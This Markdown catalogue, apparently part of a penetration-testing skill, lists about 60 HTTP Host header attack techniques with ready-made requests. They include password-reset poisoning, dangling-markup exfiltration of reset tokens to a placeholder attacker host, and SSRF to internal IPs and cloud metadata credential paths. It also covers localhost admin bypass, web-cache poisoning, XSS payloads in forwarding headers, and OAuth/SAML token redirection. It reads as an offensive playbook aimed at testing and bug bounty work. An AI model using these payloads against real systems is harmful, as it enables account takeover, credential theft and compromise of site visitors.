# Host Header Technique Catalog (55+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete request
and when to use it. Grouped §A–§H. Foundation: PortSwigger *HTTP Host header attacks* and
James Kettle's *Cracking the Lens*; advanced entries draw on OWASP WSTG, HackTricks,
PayloadsAllTheThings, and real bounty/CVE writeups. Replace noisy callbacks with your own
OAST host and keep PoCs read-only in client work. Legend: `‹…›` placeholder · `▸`
technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 12 · §B 8 · §C 8 · §D 7 · §E 7 · §F 7 · §G 5 · §H 6 = **60**
> distinct techniques. §A is *delivery* (getting your value accepted); §B–§H are
> *impact*. Pick a delivery vector (§A) × a sink (§B–§H). Full requests in `08`.

---

## §A — Delivery / injection vectors (get your value accepted)

How to smuggle an attacker-controlled host value past validation. Combine any one of
these with a §B–§H sink. Detail + parser quirks in `06-bypass-techniques.md`.

**▸ A1. Plain `Host` override ★.** The baseline — just change `Host`. Works when the app
re-uses `Host` and there is no allow-list.
```http
POST /forgot-password HTTP/1.1
Host: ‹YOUR-HOST›
```

**▸ A2. `X-Forwarded-Host` injection ★★.** The #1 bypass for a validated `Host`. Edges
and frameworks (Symfony, Spring, many Express/Node, nginx-fronted) prefer it.
```http
Host: ‹TARGET›
X-Forwarded-Host: ‹YOUR-HOST›
```

**▸ A3. `Forwarded` (RFC 7239).** Standardized forwarding header; honored where
`X-Forwarded-*` is stripped.
```http
Forwarded: host=‹YOUR-HOST›;proto=https
```

**▸ A4. `X-Host`.** Non-standard override honored by some middleware/CDNs.
```http
X-Host: ‹YOUR-HOST›
```

**▸ A5. `X-Forwarded-Server`.** Legacy proxy header, sometimes used in vhost selection.
```http
X-Forwarded-Server: ‹YOUR-HOST›
```

**▸ A6. `X-HTTP-Host-Override`.** Explicit override seen in some gateways/SDKs.
```http
X-HTTP-Host-Override: ‹YOUR-HOST›
```

**▸ A7. `X-Original-Host` / `X-Original-URL` / `X-Rewrite-URL`.** Rewrite-middleware
headers that can override host *and* routing (also ACL-bypass primitives, §D).
```http
X-Original-Host: ‹YOUR-HOST›
```

**▸ A8. Absolute-URI request line ★.** Put a full URL in the request target; some servers
prefer it over `Host`. Keep a real `Host` too so the front-end still routes.
```http
GET https://‹YOUR-HOST›/reset HTTP/1.1
Host: ‹TARGET›
```

**▸ A9. Duplicate `Host` headers ★.** Front-end validates the first, back-end/app uses
the second (or vice-versa) — classic desync of *which* Host wins.
```http
Host: ‹TARGET›
Host: ‹YOUR-HOST›
```

**▸ A10. Indented / line-folded Host.** A leading space/tab makes some parsers treat the
line as a continuation or a *second* Host they still read.
```http
Host: ‹TARGET›
 Host: ‹YOUR-HOST›
```
⚑ Obsolete line folding (RFC 7230 deprecates it) is parsed inconsistently — exactly the
seam you want (pairs with `../request-smuggling`).

**▸ A11. Port / userinfo injection in Host.** Append `:payload` or `@`; the app often
builds links from the whole string.
```http
Host: ‹TARGET›:‹YOUR-HOST›          Host: ‹TARGET›:80@‹YOUR-HOST›
```

**▸ A12. Supplied-via-parameter / `:authority` / scheme flip.** The host arrives through
a query/body param the app treats as the host, the HTTP/2 `:authority`, or you flip
`X-Forwarded-Proto` to change the generated scheme.
```http
:authority: ‹YOUR-HOST›            X-Forwarded-Proto: http      (downgrade links)
?host=‹YOUR-HOST›  /  ?next_host=  (app-specific host params)
```

---

## §B — Password-reset & link poisoning (app-logic → ATO)

Deliver any §A vector into an endpoint that emails/renders an absolute link. Full
walkthroughs in `04`.

**▸ B1. Classic reset poisoning ★.** Poison `Host`; the reset email's link points at you;
victim clicks → their token hits your logs.
```http
POST /forgot-password HTTP/1.1
Host: ‹YOUR-HOST›
...
username=victim
```

**▸ B2. `X-Forwarded-Host` reset poisoning ★★.** When `Host` is validated but the link is
built from `X-Forwarded-Host` (PortSwigger's reset-poisoning-via-middleware lab).
```http
POST /forgot-password HTTP/1.1
Host: ‹TARGET›
X-Forwarded-Host: ‹YOUR-HOST›
```

**▸ B3. Dangling-markup token exfil ★.** Victim won't click, but the email *renders*.
Inject an unterminated tag so the HTML after your host (the token) is sent to you when
the mail client loads the image.
```http
X-Forwarded-Host: ‹YOUR-HOST›/'><img src='//‹YOUR-HOST›/log?
```
→ email becomes `…href='https://‹YOUR-HOST›/'><img src='//‹YOUR-HOST›/log?/reset?token=‹TOKEN›'>`

**▸ B4. Dual-Host reset split.** Validation reads Host #1 (`‹TARGET›`), link builder reads
Host #2 (`‹YOUR-HOST›`).
```http
Host: ‹TARGET›
Host: ‹YOUR-HOST›
```

**▸ B5. Port-injection reset.** Allow-list checks the hostname but concatenates the port;
smuggle your host in the port slot so the link's authority becomes yours.
```http
Host: ‹TARGET›:‹YOUR-HOST›
```
⚑ Works when the link is `https://‹TARGET›:‹YOUR-HOST›/reset?token=…` and the browser/mail
client parses the port segment as a host (or you use `@`, A11).

**▸ B6. Absolute-URI reset.** Request target carries your host while `Host:` keeps the
front-end routing to the real app.
```http
POST https://‹YOUR-HOST›/forgot-password HTTP/1.1
Host: ‹TARGET›
```

**▸ B7. Open-redirect-assisted reset.** Host is allow-listed, but the app appends a path
you influence, or the link passes through an on-site open redirect (`../open-redirect`);
chain so the final hop lands on you while the host stays `‹TARGET›`.
```
link = https://‹TARGET›/redirect?url=//‹YOUR-HOST›/?token=...
```

**▸ B8. Secondary flows (invite/verify/magic-link/2FA-setup).** Same poisoning against
email-verification, team-invite, magic-login, device-confirm, or MFA-enrollment links —
each leaks a sensitive token/credential. Enumerate every email the app sends.

---

## §C — Routing-based SSRF (infra forwards your request)

No reflection needed — the front-end *fetches* a host you name. Full method in `05`.

**▸ C1. OOB routing probe ★.** Point Host at your collaborator; a DNS/HTTP hit proves the
proxy resolves and connects to arbitrary hosts.
```http
GET / HTTP/1.1
Host: ‹CANARY›.oast.site
```

**▸ C2. Internal IP pivot ★.** Swap to RFC1918 / link-local addresses; diff status/length
to find live internal services.
```http
Host: 192.168.0.1      Host: 10.0.0.1      Host: 127.0.0.1
```

**▸ C3. Cloud metadata via routing ★.** Reach the metadata service from the edge.
```http
Host: 169.254.169.254
Host: metadata.google.internal
```
→ then request `/latest/meta-data/iam/security-credentials/` etc. (→ `../ssrf/04-cloud-metadata.md`).

**▸ C4. Internal vhost / admin-panel selection.** Name an internal hostname the proxy
knows, reaching a site not meant to be public.
```http
Host: intranet.‹TARGET›        Host: admin.internal       Host: jira.corp
```

**▸ C5. Absolute-URI routing (full SSRF control).** Request line names the internal target
explicitly; the proxy honors the request target.
```http
GET http://169.254.169.254/latest/meta-data/ HTTP/1.1
Host: ‹TARGET›
```

**▸ C6. Host override for routing.** When raw `Host` is pinned by the edge, route via a
forwarding header the next hop trusts.
```http
Host: ‹TARGET›
X-Forwarded-Host: 169.254.169.254
```

**▸ C7. Connection-state / first-request routing ★.** The proxy routes the *whole
keep-alive connection* by the **first** request's Host; smuggle a second request to an
internal host on the same connection. (→ `../request-smuggling/05-advanced-desync.md`.)
```
req1 Host: ‹TARGET›  (routes the connection)
req2 Host: 192.168.0.1  (follows req1's route, reaches internal)
```

**▸ C8. Port-scan / service-sweep via Host.** Vary `Host: internal:‹PORT›` to map
internal services behind the proxy; time/length differences reveal open ports.
```http
Host: 127.0.0.1:8080      Host: 127.0.0.1:6379      Host: 127.0.0.1:9200
```

---

## §D — Authentication & access-control bypass

Trust decisions keyed on the host value.

**▸ D1. `Host: localhost` admin unlock ★.** Endpoints gated to "localhost == internal".
```http
GET /admin HTTP/1.1
Host: localhost
```

**▸ D2. Loopback / internal-name variants.** Same idea, different spellings that dodge a
narrow string check.
```http
Host: 127.0.0.1    Host: 127.1    Host: [::1]    Host: 0.0.0.0    Host: localhost.
```

**▸ D3. Override-header internal gating.** The "are you internal?" check reads a
forwarding header instead of the socket.
```http
X-Forwarded-Host: localhost
X-Forwarded-For: 127.0.0.1
```

**▸ D4. Host-based feature/debug toggle.** Debug consoles, actuator/metrics, GraphQL
playground, or swagger enabled only for a given host → set that host.
```http
Host: dev.‹TARGET›      Host: staging.‹TARGET›      Host: localhost
```

**▸ D5. Password-reset / token validation keyed on Host.** A reset or email-confirm check
that only verifies the token *and* a matching host — spoof the host to pass.

**▸ D6. CSRF / same-origin check satisfied via Host.** Weak anti-CSRF comparing to Host
rather than a true Origin; set Host to the expected value to satisfy it (supporting flaw).

**▸ D7. Multi-tenant scoping bypass.** Data/tenant chosen by Host → set another tenant's
host to read/act in their context (also a business-logic flaw).
```http
Host: victim-tenant.‹TARGET›
```

---

## §E — Web-cache poisoning & deception (self-impact → mass-impact)

Turn a Host reflection into a stored attack for every visitor. Mechanics in
`../web-cache`; this is the Host-specific injection.

**▸ E1. Unkeyed `X-Forwarded-Host` poisoning ★★.** The header changes the response
(reflected absolute URL) but is **not** in the cache key → poison the shared entry.
```http
GET /en/home HTTP/1.1
Host: ‹TARGET›
X-Forwarded-Host: ‹YOUR-HOST›
```
Confirm reflection, then confirm a no-header request gets the poisoned copy (cache hit).

**▸ E2. Cache-poisoned open redirect.** Poison a cacheable `Location`/meta-refresh built
from Host → every visitor to that URL is redirected to you.

**▸ E3. Cache-poisoned XSS.** The reflected Host lands unencoded in cached HTML/JS (`<base
href>`, inline config) → stored XSS for all cache consumers (chain §G).

**▸ E4. Cache-poisoned resource import via `<base href>`.** Poisoned `<base>` in a cached
page repoints relative scripts to your host → run JS on every visitor.

**▸ E5. Cache DoS via Host.** Oversized/invalid Host or a header combo that makes the
origin emit an error, cached under a normal key → the page is broken for everyone (CPDoS
class).
```http
X-Forwarded-Host: ‹very-long-or-invalid-value›
```

**▸ E6. Cache-key normalization / fat-GET tricks.** Exploit how the cache normalizes Host
(case, trailing dot, port) to land your poisoned variant on the victim's key
(→ `../web-cache/05-advanced-and-key-manipulation.md`).

**▸ E7. Cache deception + Host/path confusion.** Combine a poisoned/ambiguous Host with a
path-confusion trick so an authenticated victim's response is stored in a cache you can
read (→ `../web-cache/04-cache-deception.md`).

---

## §F — Absolute-URL / redirect / link-generation abuse

The app builds a URL or redirect from Host and reflects it (no cache needed for
single-victim phishing; add §E for mass impact).

**▸ F1. Open redirect via Host-built `Location` ★.** A redirect that targets the request
host → point it at you.
```http
GET /login HTTP/1.1
Host: ‹YOUR-HOST›        → Location: https://‹YOUR-HOST›/dashboard
```

**▸ F2. `<base href>` hijack.** Reflected Host in `<base>` repoints every relative
resource/form to you — JS, CSS, and credential-bearing form posts.
```http
X-Forwarded-Host: ‹YOUR-HOST›   → <base href="https://‹YOUR-HOST›/">
```

**▸ F3. Canonical / `og:url` / SEO poisoning.** Poisoned `<link rel=canonical>` or
`og:url` → SEO hijack, link-preview spoofing, or search-result takeover.

**▸ F4. `Link:` / pagination / API `servers[].url`.** Poisoned next/prev `Link` headers or
OpenAPI/Swagger server URLs steer clients/consumers to your host.

**▸ F5. Scheme-downgrade via `X-Forwarded-Proto`.** Flip generated links from `https` to
`http`, enabling MITM/downgrade or a redirect loop.
```http
X-Forwarded-Proto: http
```

**▸ F6. CSP `report-uri` / webhook / callback URL poisoning.** Host-derived reporting or
callback endpoints point at you → leak referers/tokens or get SSRF-style callbacks.

**▸ F7. Email-content / branding spoofing.** Transactional email that renders "visit
https://<host>" from the request host → phishing content from the legitimate sender.

---

## §G — Host-reflected XSS & HTML injection

The Host value lands in HTML/JS unencoded. Low-impact alone; lethal when cached (§E) or
smuggling-delivered (`../request-smuggling`).

**▸ G1. Reflected XSS via `X-Forwarded-Host` ★.** Forwarding headers skip the char
validation applied to `Host`.
```http
X-Forwarded-Host: ‹TARGET›"><svg onload=print()>
```

**▸ G2. Attribute-context break in `<base>`/`<link>`/`<meta>`.** Close the attribute and
inject.
```http
X-Forwarded-Host: x"></base><script>print()</script>
```

**▸ G3. JS-string context (inline config).** Host echoed into `var host="…"`; break the
string.
```http
X-Forwarded-Host: ";print();//
```

**▸ G4. Dangling-markup data exfil (no JS).** For strict-CSP pages — leak the following
markup (tokens/CSRF) via an unterminated attribute (as B3, but on-page).
```http
X-Forwarded-Host: ‹YOUR-HOST›/'><img src='//‹YOUR-HOST›/c?
```

**▸ G5. Error-page / debug-page reflection.** Framework error/debug pages that echo the
host unencoded; combine with a method/path that forces the error, then cache it (§E) to
make it stored.

---

## §H — OAuth/SAML/SSO & advanced chains

**▸ H1. OAuth `redirect_uri` from Host ★.** Authorization server/app builds the callback
from the request host → the code/token is delivered to you → ATO.
```http
Host: ‹YOUR-HOST›      (then complete the flow; code lands on ‹YOUR-HOST›/callback)
```
(→ `../oauth-saml/02-oauth-attacks.md`.)

**▸ H2. SAML ACS / issuer poisoning.** `AssertionConsumerServiceURL` or issuer derived
from Host → the signed assertion / `RelayState` is posted to your host (→ `../oauth-saml/05-saml.md`).

**▸ H3. OIDC `issuer` / discovery poisoning.** Host-derived `issuer` in
`/.well-known/openid-configuration` → downstream clients trust your metadata.

**▸ H4. Routing SSRF → internal auth service.** Chain §C to reach an internal SSO/token
endpoint the public app wouldn't expose, then mint/steal tokens.

**▸ H5. Smuggling-delivered Host poisoning ★.** Use request smuggling to inject a poisoned
Host/`X-Forwarded-Host` into *another user's* request → their reset link / response is
poisoned (turns self-XSS or self-reset into victim-targeted). (→ `../request-smuggling/06-exploitation.md`.)

**▸ H6. Blind internal-tool landing.** Host value stored and later rendered/fetched by an
internal dashboard, log viewer, or webhook consumer → blind XSS or blind SSRF; plant a
uniquely-tagged OAST payload and wait (`09`).

---

## Choosing fast

- Want ATO fastest? → §B (reset poisoning) with an §A delivery vector; escalate in `07`.
- See a proxy / no reflection? → §C (routing SSRF), confirm with an OAST canary.
- Reflection in a *cacheable* response? → §E (poison it) → mass impact.
- `Location`/`<base>`/canonical reflects? → §F (redirect / resource hijack).
- Admin/debug gated by host? → §D (`localhost` + override variants).
- OAuth/SAML in play? → §H and `../oauth-saml`.
- Raw `Host` validated? → climb the §A matrix (`X-Forwarded-Host` first) and `06`.
